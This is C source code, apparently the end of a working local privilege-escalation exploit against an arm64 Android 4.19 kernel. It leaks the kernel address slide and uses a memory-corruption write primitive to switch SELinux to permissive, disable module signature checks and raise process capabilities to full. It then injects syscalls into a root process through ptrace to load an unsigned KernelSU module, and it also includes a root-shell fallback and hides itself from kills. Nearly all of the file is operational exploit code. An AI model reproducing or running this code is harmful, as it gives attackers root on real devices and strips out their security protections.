struct cph_arm64_regs { unsigned long regs[31]; unsigned long sp; unsigned long pc; unsigned long pstate; };

static int cph_getregs(pid_t tid, struct cph_arm64_regs *r) {
    struct iovec iov = { r, sizeof(*r) };
    return ptrace(PTRACE_GETREGSET, tid, (void *)NT_PRSTATUS, &iov);
}
static int cph_setregs(pid_t tid, struct cph_arm64_regs *r) {
    struct iovec iov = { r, sizeof(*r) };
    return ptrace(PTRACE_SETREGSET, tid, (void *)NT_PRSTATUS, &iov);
}
static int cph_poke(pid_t tid, unsigned long addr, const void *src, size_t len) {
    const unsigned char *p = (const unsigned char *)src;
    size_t off = 0;
    while (off < len) {
        unsigned long a = addr + off;
        unsigned long aligned = a & ~7UL;
        size_t skip = a - aligned;
        unsigned char buf[8];
        errno = 0;
        long cur = ptrace(PTRACE_PEEKDATA, tid, (void *)aligned, NULL);
        if (cur == -1 && errno) return -1;
        memcpy(buf, &cur, 8);
        size_t n = 8 - skip;
        if (n > len - off) n = len - off;
        memcpy(buf + skip, p + off, n);
        unsigned long word;
        memcpy(&word, buf, 8);
        if (ptrace(PTRACE_POKEDATA, tid, (void *)aligned, (void *)word) != 0) return -1;
        off += n;
    }
    return 0;
}
static unsigned long cph_find_svc(pid_t tid) {
    char path[64];
    snprintf(path, sizeof(path), "/proc/%d/maps", (int)tid);
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    char line[512];
    unsigned long fallback = 0;
    while (fgets(line, sizeof(line), f)) {
        unsigned long a = 0, b = 0;
        char perms[8] = {0}, name[256] = {0};
        int nf = sscanf(line, "%lx-%lx %7s %*s %*s %*s %255s", &a, &b, perms, name);
        if (nf < 3 || perms[2] != 'x') continue;
        int prefer = (strstr(name, "libc.so") != NULL) || (strstr(name, "libc.") != NULL) || strstr(name, "[vdso]");
        if (!prefer && fallback) continue;
        unsigned char buf[4096];
        unsigned long found = 0;
        for (unsigned long addr = a; addr + 4 <= b && !found; addr += sizeof(buf)) {
            size_t len = (b - addr) < sizeof(buf) ? (b - addr) : sizeof(buf);
            struct iovec loc = { buf, len }, rem = { (void *)addr, len };
            ssize_t got = process_vm_readv(tid, &loc, 1, &rem, 1, 0);
            if (got < 4) break;
            for (ssize_t i = 0; i + 4 <= got; i += 4) {
                unsigned int ins;
                memcpy(&ins, buf + i, 4);
                if (ins == 0xd4000001U) { found = addr + (unsigned long)i; break; }
            }
        }
        if (found) {
            if (prefer) { fclose(f); return found; }
            if (!fallback) fallback = found;
        }
    }
    fclose(f);
    return fallback;
}
static long cph_inject_syscall(pid_t tid, unsigned long svc, long nr, long a0, long a1, long a2, long a3) {
    struct cph_arm64_regs save, r;
    if (cph_getregs(tid, &save) != 0) return -100000;
    r = save;
    r.regs[8] = (unsigned long)nr;
    r.regs[0] = (unsigned long)a0;
    r.regs[1] = (unsigned long)a1;
    r.regs[2] = (unsigned long)a2;
    r.regs[3] = (unsigned long)a3;
    r.pc = svc;
    if (cph_setregs(tid, &r) != 0) return -100001;
    int st = 0;
    if (ptrace(PTRACE_SYSCALL, tid, 0, 0) != 0) return -100002;
    if (waitpid(tid, &st, __WALL) != tid) return -100003;
    if (ptrace(PTRACE_SYSCALL, tid, 0, 0) != 0) return -100004;
    if (waitpid(tid, &st, __WALL) != tid) return -100005;
    struct cph_arm64_regs out;
    long ret = -100006;
    if (cph_getregs(tid, &out) == 0) ret = (long)out.regs[0];
    cph_setregs(tid, &save);
    return ret;
}
static int cph_proc_eligible(pid_t pid, char *comm_out, size_t comm_sz) {
    char path[64], line[256];
    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    int uid0 = -1, seccomp = -1;
    unsigned long long capeff = 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "Uid:", 4)) { unsigned u = 0; if (sscanf(line + 4, "%u", &u) == 1) uid0 = (int)u; }
        else if (!strncmp(line, "Seccomp:", 8)) { seccomp = atoi(line + 8); }
        else if (!strncmp(line, "CapEff:", 7)) { capeff = strtoull(line + 7, NULL, 16); }
    }
    fclose(f);
    if (uid0 != 0 || seccomp != 0) return 0;
    if ((capeff & ((1ULL << 16) | (1ULL << 19))) != ((1ULL << 16) | (1ULL << 19))) return 0;
    snprintf(path, sizeof(path), "/proc/%d/comm", (int)pid);
    f = fopen(path, "r");
    if (!f) return 0;
    if (!fgets(line, sizeof(line), f)) { fclose(f); return 0; }
    fclose(f);
    line[strcspn(line, "\n")] = 0;
    snprintf(comm_out, comm_sz, "%s", line);
    return 1;
}
static pid_t cph_pick_target(char *comm_out, size_t comm_sz, const pid_t *exclude, int nex) {
    static const char *prefer[] = {
        "thermal-engine", "msm_irqbalance", "installd", "storaged",
        "android.hardware.thermal", "ueventd", "vold", "init", "zygote64"
    };
    pid_t best = -1;
    char best_comm[64] = {0};
    int best_rank = 9999;
    DIR *d = opendir("/proc");
    if (!d) return -1;
    struct dirent *de;
    while ((de = readdir(d)) != NULL) {
        if (de->d_name[0] < '0' || de->d_name[0] > '9') continue;
        pid_t pid = (pid_t)atoi(de->d_name);
        if (pid <= 1 || pid == getpid() || pid == getppid()) continue;
        int skip = 0;
        for (int i = 0; i < nex; i++) if (exclude[i] == pid) { skip = 1; break; }
        if (skip) continue;
        char comm[64] = {0};
        if (!cph_proc_eligible(pid, comm, sizeof(comm))) continue;
        int rank = 100 + (int)pid;
        for (unsigned i = 0; i < sizeof(prefer) / sizeof(prefer[0]); i++) {
            if (strcmp(comm, prefer[i]) == 0) { rank = (int)i; break; }
        }
        if (rank < best_rank) { best_rank = rank; best = pid; snprintf(best_comm, sizeof(best_comm), "%s", comm); }
    }
    closedir(d);
    if (best > 0) snprintf(comm_out, comm_sz, "%s", best_comm);
    return best;
}
static pid_t cph_pick_thread(pid_t pid, unsigned long *svc_out) {
    char td[64];
    snprintf(td, sizeof(td), "/proc/%d/task", (int)pid);
    DIR *d = opendir(td);
    if (!d) return -1;
    struct dirent *de;
    pid_t chosen = -1;
    while ((de = readdir(d)) != NULL) {
        if (de->d_name[0] < '0' || de->d_name[0] > '9') continue;
        pid_t tid = (pid_t)atoi(de->d_name);
        char sp[96], line[256];
        snprintf(sp, sizeof(sp), "/proc/%d/task/%d/stat", (int)pid, (int)tid);
        FILE *f = fopen(sp, "r");
        if (!f) continue;
        char st = 0;
        if (fgets(line, sizeof(line), f)) {
            char *rp = strrchr(line, ')');
            if (rp && rp[1] == ' ') st = rp[2];
        }
        fclose(f);
        if (st != 'S' && st != 'R') continue;
        unsigned long svc = cph_find_svc(tid);
        if (svc) { chosen = tid; *svc_out = svc; break; }
    }
    closedir(d);
    return chosen;
}
static int cph_ptrace_finit_module(const char *path, const char *params, int *err_out) {
    *err_out = 0;
    pid_t tried[12];
    int ntried = 0;
    for (int attempt = 0; attempt < 8; attempt++) {
        char comm[64] = {0};
        pid_t pid = cph_pick_target(comm, sizeof(comm), tried, ntried);
        if (pid <= 0) break;
        tried[ntried++] = pid;
        unsigned long svc = 0;
        pid_t tid = cph_pick_thread(pid, &svc);
        if (tid <= 0 || !svc) {
            logmsg("[ptrace] target pid=%d (%s): no usable thread/svc", (int)pid, comm);
            continue;
        }
        if (ptrace(PTRACE_ATTACH, tid, 0, 0) != 0) {
            *err_out = errno;
            logmsg("[ptrace] attach pid=%d tid=%d (%s) failed errno=%d", (int)pid, (int)tid, comm, errno);
            continue;
        }
        int st = 0;
        if (waitpid(tid, &st, __WALL) != tid) {
            *err_out = errno ? errno : ECHILD;
            logmsg("[ptrace] waitpid pid=%d tid=%d failed errno=%d", (int)pid, (int)tid, errno);
            ptrace(PTRACE_DETACH, tid, 0, 0);
            continue;
        }
        int rc = -1, got_result = 0;
        struct cph_arm64_regs regs;
        if (cph_getregs(tid, &regs) != 0) {
            *err_out = EIO;
            logmsg("[ptrace] getregs tid=%d failed errno=%d", (int)tid, errno);
        } else {
            unsigned long str_addr = (regs.sp - 0x800) & ~15UL;
            char pathbuf[256], parambuf[128];
            snprintf(pathbuf, sizeof(pathbuf), "%s", path);
            snprintf(parambuf, sizeof(parambuf), "%s", params ? params : "");
            if (cph_poke(tid, str_addr, pathbuf, strlen(pathbuf) + 1) != 0 ||
                cph_poke(tid, str_addr + 256, parambuf, strlen(parambuf) + 1) != 0) {
                *err_out = EIO;
                logmsg("[ptrace] poke strings tid=%d failed errno=%d", (int)tid, errno);
            } else {
                long fd = cph_inject_syscall(tid, svc, __NR_openat, AT_FDCWD, (long)str_addr, O_RDONLY | O_CLOEXEC, 0);
                if (fd < 0) {
                    *err_out = (int)(-fd);
                    logmsg("[ptrace] injected openat tid=%d -> %ld", (int)tid, fd);
                } else {
                    long frc = cph_inject_syscall(tid, svc, __NR_finit_module, fd, (long)(str_addr + 256), 0, 0);
                    cph_inject_syscall(tid, svc, __NR_close, fd, 0, 0, 0);
                    got_result = 1;
                    if (frc == 0) { rc = 0; *err_out = 0; }
                    else if (frc < -4095) { rc = -1; *err_out = (int)(-frc); }
                    else { rc = (int)frc; *err_out = rc ? errno : 0; }
                    logmsg("[ptrace] injected finit_module tid=%d pid=%d (%s) -> %ld errno=%d", (int)tid, (int)pid, comm, frc, *err_out);
                }
            }
        }
        ptrace(PTRACE_DETACH, tid, 0, 0);
        if (got_result) return rc;
    }
    if (!*err_out) *err_out = ESRCH;
    logmsg("[ptrace] no eligible target succeeded (tried=%d errno=%d)", ntried, *err_out);
    return -1;
}

/* Install ksud + relocated 4.19 LKM and load it. In app mode the finit_module
 * syscall runs in an attached seccomp=0 root thread (app seccomp kills it). */
static const char *g_ko_dst = "/data/adb/ksu/lib/android12-4.19_kernelsu.ko";

/* Stage relocated LKM + ksud into /data/adb while the worker still has the
 * app uid and full effective caps (SELinux permissive). */
static int cph_ksu_stage_files(void) {
    mkdir_p("/data/adb", 0755);
    mkdir_p("/data/adb/ksu", 0755);
    mkdir_p("/data/adb/ksu/lib", 0755);
    mkdir_p("/data/adb/ksu/bin", 0755);
    mkdir_p("/data/adb/modules", 0755);
    const char *ko_src = workf("kernelsu.ko");
    const char *ko_patched = workf("ksu-patched.ko");
    const char *ksud_src = workf("ksud-official");
    int rok = cph_relocate_ko(ko_src, ko_patched, g_slide);
    int rc1 = rok == 0 ? copy_file(ko_patched, g_ko_dst, 0644) : -1;
    int rc2 = copy_file(ksud_src, "/data/adb/ksud.new", 0755);
    int rr = rc2 == 0 ? rename("/data/adb/ksud.new", "/data/adb/ksud") : -1;
    logmsg("[cph] ksu install reloc=%d ko_copy=%d ksud_copy=%d rename=%d errno=%d", rok, rc1, rc2, rr, errno);
    if (rc1 != 0 || rr != 0) {
        write_marker("cph_ksu", "install_fail\n");
        return -1;
    }
    chmod("/data/adb/ksud", 0755);
    unlink("/data/adb/ksu/bin/su");
    int sl1 = symlink("/data/adb/ksud", "/data/adb/ksu/bin/su");
    unlink("/data/adb/ksu/bin/ksud");
    int sl2 = symlink("/data/adb/ksud", "/data/adb/ksu/bin/ksud");
    logmsg("[cph] ksu symlinks su=%d ksud=%d", sl1, sl2);
    return 0;
}

/* Load the staged module.  In app mode this runs after setresuid(0): ptrace
 * to the root target only needs a matching uid (no Yama on CPH2333) and
 * SELinux is still permissive until the LKM's late-load init enforces it
 * again.  finit_module itself executes in the root target thread. */
static int cph_ksu_load_module(void) {
    int load_rc = -1, load_err = 0;
    if (g_app_mode) {
        load_rc = cph_ptrace_finit_module(g_ko_dst, "allow_shell=1", &load_err);
    } else {
        int kfd = open(g_ko_dst, O_RDONLY | O_CLOEXEC);
        errno = 0;
        load_rc = kfd >= 0 ? (int)syscall(SYS_finit_module, kfd, "allow_shell=1", 0) : -1;
        load_err = errno;
        if (kfd >= 0) close(kfd);
    }
    logmsg("[cph] module load rc=%d errno=%d (%s) method=%s", load_rc, load_err, strerror(load_err),
           g_app_mode ? "ptrace" : "direct");
    char modbuf[2048] = {0};
    /* After late-load init SELinux is enforcing again and the app domain may
     * not be allowed to read /proc/modules; finit_module rc==0 is the
     * authoritative success signal. */
    int has_mod = (load_rc == 0) ? 1 : file_contains("/proc/modules", "kernelsu", modbuf, sizeof(modbuf));
    logmsg("[cph] has_kernelsu_in_modules=%d load_rc=%d", has_mod, load_rc);
    write_marker("cph_ksu", has_mod > 0 ? "loaded\n" : "failed\n");
    return has_mod > 0 ? 0 : -1;
}

int main(int argc, char **argv) {
    char mode_buf[32];
    const char *mode = argc > 1 ? argv[1] : "perm";
    int run_id = argc > 2 ? atoi(argv[2]) : 1;
    int max_att = argc > 3 ? atoi(argv[3]) : 200;
    const char *env_work = getenv("PCLM_WORK");
    if (!env_work || !env_work[0]) env_work = getenv("GHOSTLOCK_HOME");
    if (env_work && env_work[0]) snprintf(g_work, sizeof(g_work), "%s", env_work);
    const char *env_app = getenv("PCLM_APP_MODE");
    if ((env_app && env_app[0] == '1') || getuid() >= 10000) g_app_mode = 1;
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGHUP, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    setvbuf(stdout, NULL, _IONBF, 0);
    mkdir(g_work, 0777);

    /* app mode: this process is the launcher; a worker child owns the
     * hazardous sockets and parks after success, while the launcher exits
     * with the worker's verdict so the Android app never kills the parked
     * process (killing it would close corrupted sockets). */
    if (!strcmp(mode, "app")) {
        int sp[2];
        if (pipe2(sp, O_CLOEXEC) != 0) { fprintf(stdout, "pipe failed errno=%d\n", errno); return 1; }
        pid_t w = fork();
        if (w < 0) { fprintf(stdout, "fork failed errno=%d\n", errno); return 1; }
        if (w == 0) {
            close(sp[0]);
            g_status_fd = sp[1];
            g_app_mode = 1;
            setsid();
            snprintf(mode_buf, sizeof(mode_buf), "cph");
            mode = mode_buf;
            /* worker falls through into the cph flow */
        } else {
            close(sp[1]);
            int done = 0, code = 1;
            char lb[2048];
            size_t used = 0;
            for (;;) {
                ssize_t n = read(sp[0], lb + used, sizeof(lb) - 1 - used);
                if (n <= 0) break;
                used += (size_t)n;
                lb[used] = 0;
                char *startp = lb;
                for (;;) {
                    char *nl = memchr(startp, '\n', (lb + used) - startp);
                    if (!nl) break;
                    *nl = 0;
                    if (!strncmp(startp, "DONE ", 5)) {
                        done = 1;
                        code = atoi(startp + 5);
                        fprintf(stdout, "[pclm] %s\n", startp);
                    } else if (startp[0]) {
                        fprintf(stdout, "[pclm] %s\n", startp);
                    }
                    startp = nl + 1;
                }
                size_t rem = (size_t)((lb + used) - startp);
                if (rem && startp != lb) memmove(lb, startp, rem);
                used = rem;
                if (done) break;
            }
            close(sp[0]);
            return done ? code : 1;
        }
    }

    char logp[900];
    snprintf(logp, sizeof(logp), "%s/ksu_root_%s_%d.log", g_work, mode, run_id);
    g_logfd = open(logp, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0666);
    logmsg("==== ksu_root mode=%s run_id=%d max_att=%d uid=%d app_mode=%d ====", mode, run_id, max_att, getuid(), g_app_mode);

    struct rlimit rl = { 32768, 32768 };
    setrlimit(RLIMIT_NOFILE, &rl);
    g_port_base = (run_id % 7) * 2300 + ((run_id / 7) % 7) * 300;
    g_port_base = (g_port_base * 2) % 16000;

    struct sock_filter *prog = calloc(4096, sizeof(*prog));
    if (g_app_mode) {
        /* app uid cannot perf_event_open under SELinux Enforcing: use the
         * UAR pipe_buffer leak. */
        g_slide = leak_slide_uar(prog, max_att > 0 ? max_att : 30);
    } else {
        g_slide = leak_slide();
    }
    if (!g_slide) { write_marker("stage_abort", "slide leak failed\n"); park_forever("slide leak failed"); }
    g_ktext = KTEXT_LINK_VA + g_slide;
    logmsg("[*] ktext=%#llx port_base=%d", (unsigned long long)g_ktext, g_port_base);

    if (!strcmp(mode, "slide")) {
        char sb[64]; snprintf(sb, sizeof(sb), "%#llx\n", (unsigned long long)g_slide);
        write_marker("slide.txt", sb);
        if (g_status_fd >= 0) { status_report("DONE 0"); close(g_status_fd); g_status_fd = -1; }
        return 0;
    }

    /* write spray is the per-stage kmalloc-512 option spray */

    if (!strcmp(mode, "perm")) {
        char mb[160];
        int r = run_until_one_rootgate(g_ktext + OFF_SELINUX_STATE, 0x100, check_selinux_perm, "selinux_perm", max_att, prog);
        int ok = check_selinux_perm();
        snprintf(mb, sizeof(mb), "r=%d ok=%d slide=%#llx pid=%d\n", r, ok, (unsigned long long)g_slide, getpid());
        write_marker(ok ? "perm_ok" : "perm_nohit", mb);
        sync();
        logmsg("[*] perm worker finished r=%d ok=%d -> park", r, ok);
        park_forever("perm worker done");
    }

    if (!strcmp(mode, "sig")) {
        char mb[160];
        if (!check_selinux_perm()) { logmsg("[-] sig mode needs Permissive"); write_marker("sig_needperm", "1\n"); return 12; }
        int r = run_until_one_rootgate(g_ktext + OFF_SIG_ENFORCE, 1, check_sig_enforce_off, "sig_enforce_off", max_att, prog);
        int ok = check_sig_enforce_off();
        snprintf(mb, sizeof(mb), "r=%d ok=%d slide=%#llx pid=%d\n", r, ok, (unsigned long long)g_slide, getpid());
        write_marker(ok ? "sig_ok" : "sig_nohit", mb);
        sync();
        logmsg("[*] sig worker finished r=%d ok=%d -> park", r, ok);
        park_forever("sig worker done");
    }

    if (!strcmp(mode, "pwn")) {
        write_marker("pwn_started", "1\n");
        sync();
        int ok_perm = 0, ok_sig = 0, ok_cap = 0;
        for (int r = 0; r < 4 && !ok_perm; r++) {
            if (check_selinux_perm()) { ok_perm = 1; break; }
            logmsg("[pwn] perm round %d ...", r);
            run_until_one_rootgate(g_ktext + OFF_SELINUX_STATE, 0x100, check_selinux_perm, "selinux_perm", max_att, prog);
            ok_perm = check_selinux_perm();
            sync(); sync();
            drain_spray_sockets();
        }
        logmsg("[pwn] after perm stage ok=%d", ok_perm);
        write_marker("pwn_perm_state", ok_perm ? "perm_ok\n" : "perm_fail\n");
        sync(); sync();
        if (!ok_perm) park_forever("pwn perm failed");

        for (int r = 0; r < 4 && !ok_sig; r++) {
            if (check_sig_enforce_off()) { ok_sig = 1; break; }
            logmsg("[pwn] sig round %d ...", r);
            run_until_one_rootgate(g_ktext + OFF_SIG_ENFORCE, 1, check_sig_enforce_off, "sig_enforce_off", max_att, prog);
            ok_sig = check_sig_enforce_off();
            sync(); sync();
            drain_spray_sockets();
        }
        logmsg("[pwn] after sig stage ok=%d", ok_sig);
        write_marker("pwn_sig_state", ok_sig ? "sig_ok\n" : "sig_fail\n");
        sync(); sync();
        if (!ok_sig) park_forever("pwn sig failed");

        uint64_t cred = leak_self_cred();
        if (!cred) {
            write_marker("pwn_cap_state", "cred_fail\n");
            sync(); sync();
            park_forever("pwn cred leak failed");
        }
        logmsg("[pwn] self cred=%#llx", (unsigned long long)cred);
        for (int r = 0; r < 4 && !ok_cap; r++) {
            unsigned long long cur = read_cap_eff();
            uint32_t amt = (uint32_t)(cur + 1ULL);
            logmsg("[pwn] cap_low round %d cur=%#llx amt=%#x ...", r, cur, amt);
            run_until_one_rootgate(cred + CAP_EFF_OFF, amt, check_cap_eff, "cap_effective_low", max_att, prog);
            unsigned long long ce = read_cap_eff();
            ok_cap = ((ce & 0xffffffffULL) == 0xffffffffULL);
            logmsg("[pwn] cap_low round %d ce=%#llx ok=%d", r, ce, ok_cap);
            sync(); sync();
            drain_spray_sockets();
        }
        logmsg("[pwn] final CapEff=%#llx ok_cap=%d", read_cap_eff(), ok_cap);
        write_marker("pwn_cap_state", ok_cap ? "cap_ok\n" : "cap_fail\n");
        sync(); sync();
        if (!ok_cap) park_forever("pwn cap failed");

        start_klog_streamer();
        usleep(200000);
        ksu_handoff();
        return 0;
    }

    if (!strcmp(mode, "caproot")) {
        if (!check_selinux_perm()) { logmsg("[-] caproot needs Permissive"); return 12; }
        if (!check_sig_enforce_off()) { logmsg("[-] caproot needs sig_enforce off first"); write_marker("cap_need_sig", "1\n"); return 13; }
        uint64_t cred = leak_self_cred();
        if (!cred) {
            write_marker("cred_fail", "cred leak failed\n");
            sync();
            park_forever("cred leak failed");
        }
        logmsg("[+] self cred = %#llx, writing cap_effective low (one root_gate max)...", (unsigned long long)cred);
        int r1 = run_until_one_rootgate(cred + CAP_EFF_OFF, 1, check_cap_eff, "cap_effective_low", max_att, prog);
        unsigned long long ce1 = read_cap_eff();
        logmsg("[*] cap low phase r=%d CapEff=%#llx", r1, ce1);
        if ((ce1 & 0xffffffffULL) == 0) {
            char mb[128]; snprintf(mb, sizeof(mb), "r=%d CapEff=%#llx cred=%#llx\n", r1, ce1, (unsigned long long)cred);
            write_marker("cap_nohit", mb);
            sync();
            park_forever("cap low nohit -> park immediately");
        }

        /* Low caps obtained. Drain previous AF_UNIX spray skbs safely before next spray; leave old sockets open. */
        drain_spray_sockets();
        logmsg("[*] starting cap high phase (cred+0x3c for CAP_SYSLOG)...");
        int r2 = run_until_one_rootgate(cred + CAP_EFF_OFF + 4, 1, check_cap_eff_high, "cap_effective_high", max_att, prog);
        unsigned long long ce2 = read_cap_eff();
        logmsg("[*] cap high phase r=%d CapEff=%#llx", r2, ce2);
        if (((ce2 >> 32) & 0xffffffffULL) == 0) {
            char mb[128]; snprintf(mb, sizeof(mb), "r=%d CapEff=%#llx cred=%#llx\n", r2, ce2, (unsigned long long)cred);
            write_marker("caph_nohit", mb);
            sync();
            park_forever("cap high nohit -> park immediately");
        }

        logmsg("[+] FULL CAP_EFF obtained! cap_eff=%#llx -> start klog streamer & handoff", ce2);
        start_klog_streamer();
        usleep(400000);
        ksu_handoff();
        return 0;
    }

    if (!strcmp(mode, "cph")) {
        write_marker("cph_started", "1\n");
        /* 1) SELinux -> permissive (also unlocks tracefs for the perf cred leak) */
        status_report("STEP 1 selinux");
        int ok_perm = 0;
        for (int r = 0; r < 4 && !ok_perm; r++) {
            if (check_selinux_perm()) { ok_perm = 1; break; }
            logmsg("[cph] selinux round %d", r);
            run_until_one_rootgate(g_ktext + OFF_SELINUX_STATE, 0x100, check_selinux_perm,
                                   "selinux_perm", max_att, prog);
            ok_perm = check_selinux_perm();
            sync(); sync(); drain_spray_sockets();
        }
        logmsg("[cph] selinux ok=%d", ok_perm);
        write_marker("cph_perm", ok_perm ? "ok\n" : "fail\n");
        if (!ok_perm) park_forever("cph selinux failed");

        /* 2) leak our own cred via perf kmem_cache_alloc tracepoint */
        status_report("STEP 2 cred");
        uint64_t cred = leak_self_cred();
        logmsg("[cph] self cred=%#llx", (unsigned long long)cred);
        if (!cred || (cred >> 48) != 0xffffULL) {
            write_marker("cph_cred", "fail\n");
            park_forever("cph cred leak failed");
        }
        write_marker("cph_cred", "ok\n");

        /* 3) cred->cap_effective low -> 0xffffffff (gives CAP_SETUID/CAP_SETGID) */
        status_report("STEP 3 caps");
        for (int r = 0; r < 4 && !check_cap_eff_full(); r++) {
            uint32_t oldv = (uint32_t)read_status_cap("CapEff");
            uint32_t amt = oldv + 1U;
            logmsg("[cph] cap_eff round %d old=%#x amt=%#x", r, oldv, amt);
            run_until_one_rootgate(cred + 0x38, amt, check_cap_eff_full, "cap_eff", max_att, prog);
            sync(); sync(); drain_spray_sockets();
        }
        logmsg("[cph] CapEff now=%#llx ok=%d", read_status_cap("CapEff"), check_cap_eff_full());
        if (!check_cap_eff_full()) park_forever("cph cap_eff failed");

        /* 4) cred->cap_bset is not needed in app mode: we keep the app uid
         *    (no setresuid) and capability checks only consult cap_effective,
         *    which is already fully raised above. */
        if (!g_app_mode) {
            for (int r = 0; r < 4 && !check_cap_bnd_full(); r++) {
                uint32_t oldv = (uint32_t)read_status_cap("CapBnd");
                uint32_t amt = oldv + 1U;
                logmsg("[cph] cap_bnd round %d old=%#x amt=%#x", r, oldv, amt);
                run_until_one_rootgate(cred + 0x40, amt, check_cap_bnd_full, "cap_bnd", max_att, prog);
                sync(); sync(); drain_spray_sockets();
            }
            logmsg("[cph] CapBnd now=%#llx ok=%d", read_status_cap("CapBnd"), check_cap_bnd_full());
            if (!check_cap_bnd_full()) park_forever("cph cap_bnd failed");
        } else {
            logmsg("[cph] app mode: cap_bnd rootgate skipped (effective caps already full)");
        }

        /* 4b) sig_enforce -> 0 (4th and last rootgate) so an unsigned 4.19
         *     KernelSU LKM can be loaded. */
        status_report("STEP 4 sig");
        for (int r = 0; r < 4 && !check_sig_enforce_off(); r++) {
            logmsg("[cph] sig_enforce round %d", r);
            run_until_one_rootgate(g_ktext + OFF_SIG_ENFORCE, 1, check_sig_enforce_off,
                                   "sig_enforce_off", max_att, prog);
            sync(); sync(); drain_spray_sockets();
        }
        logmsg("[cph] sig_enforce off=%d", check_sig_enforce_off());
        write_marker("cph_sig", check_sig_enforce_off() ? "ok\n" : "fail\n");
        if (!check_sig_enforce_off()) park_forever("cph sig_enforce failed");

        /* 5) become uid 0. setresgid is killed by app seccomp (SIGSYS), so the
         *    app path only calls setresuid; gid stays the app gid and DAC
         *    overrides come from the full capability sets gained via bset. */
        status_report("STEP 5 uid0");
        if (!g_app_mode) {
            int gr = setresgid(0, 0, 0);
            logmsg("[cph] setresgid=%d errno=%d", gr, gr ? errno : 0);
            int ur = setresuid(0, 0, 0);
            logmsg("[cph] setresuid=%d errno=%d uid=%d euid=%d gid=%d egid=%d", ur, ur ? errno : 0,
                   getuid(), geteuid(), getgid(), getegid());
            if (getuid() != 0 || geteuid() != 0) {
                write_marker("cph_uid", "fail\n");
                park_forever("cph setresuid failed");
            }
        } else {
            /* App processes inherit SECBIT_NOROOT + no_new_privs from zygote,
             * so setresuid(0) would recalculate CapEff/CapPrm from the still
             * empty permitted set and drop our patched effective caps.
             * Keep the app uid and operate on the patched cred->cap_effective
             * (full) while SELinux is permissive. */
            logmsg("[cph] app mode: keep uid=%d euid=%d (setresuid skipped to preserve CapEff)", getuid(), geteuid());
            if ((read_status_cap("CapEff") & 0xffffffffULL) != 0xffffffffULL) {
                write_marker("cph_uid", "fail\n");
                park_forever("cph app CapEff not full");
            }
        }
        write_marker("cph_uid", "ok\n");
        logmsg("[cph] CapEff=%#llx CapPrm=%#llx CapBnd=%#llx", read_status_cap("CapEff"),
               read_status_cap("CapPrm"), read_status_cap("CapBnd"));
        if (g_app_mode) {
            /* full effective caps + permissive: leave the app's phantom
             * cgroup and lower oom_score_adj before loading the LKM so the
             * parked hazardous fds cannot be torn down by a process trim. */
            harden_park_process("app-caps");
        }

        /* 6) install ksud + relocated 4.19 LKM and load it (ptrace injection in
         *    app mode because app seccomp kills finit_module). */
        status_report("STEP 6 lkm");
        int ksu_ok = -1;
        int stage_ok = cph_ksu_stage_files();
        if (stage_ok == 0) {
            if (g_app_mode) {
                /* Drop to uid 0 now that every file operation is done and
                 * SELinux is still permissive.  The parked worker keeps the
                 * hazardous sockets, and with uid 0 + root cgroups (already
                 * set by harden_park(app-caps)) ColorOS force-stop/uninstall/
                 * phantom trim of the app uid can no longer kill it and tear
                 * those sockets down into a kernel panic. */
                int ur0 = setresuid(0, 0, 0);
                logmsg("[cph] pre-lkm setresuid(0)=%d errno=%d uid=%d euid=%d CapEff=%#llx",
                       ur0, ur0 ? errno : 0, getuid(), geteuid(), read_status_cap("CapEff"));
                if (ur0 == 0) ksu_ok = cph_ksu_load_module();
            } else {
                ksu_ok = cph_ksu_load_module();
            }
        }
        if (ksu_ok == 0) {
            logmsg("RESULT=OK root manager ready: com.resukisu.resukisu");
            logmsg("KernelSU ready via com.resukisu.resukisu (4.19 LKM)");
            logmsg("HANDOFF-SUMMARY handoff=ok manager=com.resukisu.resukisu");
            write_marker("cph_done", "ok\n");
            sync(); sync();
            status_report("DONE 0");
            if (g_app_mode) {
                if (g_status_fd >= 0) { close(g_status_fd); g_status_fd = -1; }
                harden_park_process("app");
                close(1);
                park_forever("cph app worker done");
            }
        } else {
            logmsg("RESULT=FAIL lkm handoff failed");
            write_marker("cph_done", "fail\n");
            sync();
            status_report("DONE 1");
            if (g_app_mode) {
                if (g_status_fd >= 0) { close(g_status_fd); g_status_fd = -1; }
                harden_park_process("app-fail");
                close(1);
                park_forever("cph app worker lkm handoff failed");
            }
        }

        if (!g_app_mode) {
            /* 7) legacy shell path: fork a root helper; parent must never exec/close its hazardous fds */
            unlink("/data/local/tmp/cph_root_proof");
            unlink("/data/local/tmp/root_action.log");
            pid_t cpid = fork();
            if (cpid == 0) {
                setsid();
                signal(SIGHUP, SIG_IGN); signal(SIGINT, SIG_IGN); signal(SIGTERM, SIG_IGN);
                int pf = open("/data/local/tmp/cph_root_proof", O_WRONLY | O_CREAT | O_TRUNC, 0666);
                if (pf >= 0) {
                    char pb[192];
                    int pl = snprintf(pb, sizeof(pb), "uid=%d euid=%d gid=%d egid=%d CapEff=%#llx CapBnd=%#llx\n",
                                      getuid(), geteuid(), getgid(), getegid(),
                                      read_cap_eff(), read_status_cap("CapBnd"));
                    ssize_t wr = write(pf, pb, (size_t)pl); (void)wr; close(pf);
                }
                int lf = open("/data/local/tmp/root_action.log", O_WRONLY | O_CREAT | O_APPEND, 0666);
                if (lf >= 0) { dup2(lf, 0); dup2(lf, 1); dup2(lf, 2); if (lf > 2) close(lf); }
                execl("/system/bin/sh", "sh", "/data/local/tmp/root_run.sh", NULL);
                _exit(31);
            }
            int proof = 0;
            for (int w = 0; w < 100; w++) {
                usleep(50000);
                if (access("/data/local/tmp/cph_root_proof", F_OK) == 0) { proof = 1; break; }
                int st = 0;
                if (waitpid(cpid, &st, WNOHANG) == cpid) {
                    logmsg("[cph] root child died early status=%#x", st);
                    break;
                }
            }
            write_marker("cph_root", proof ? "ok\n" : "fail\n");
            logmsg("[cph] root proof=%d child=%d; parking parent", proof, (int)cpid);
            status_report("DONE 0");
            park_forever("cph root helper running");
        }
        return 0;
    }

    logmsg("unknown mode %s", mode);
    return 2;
}
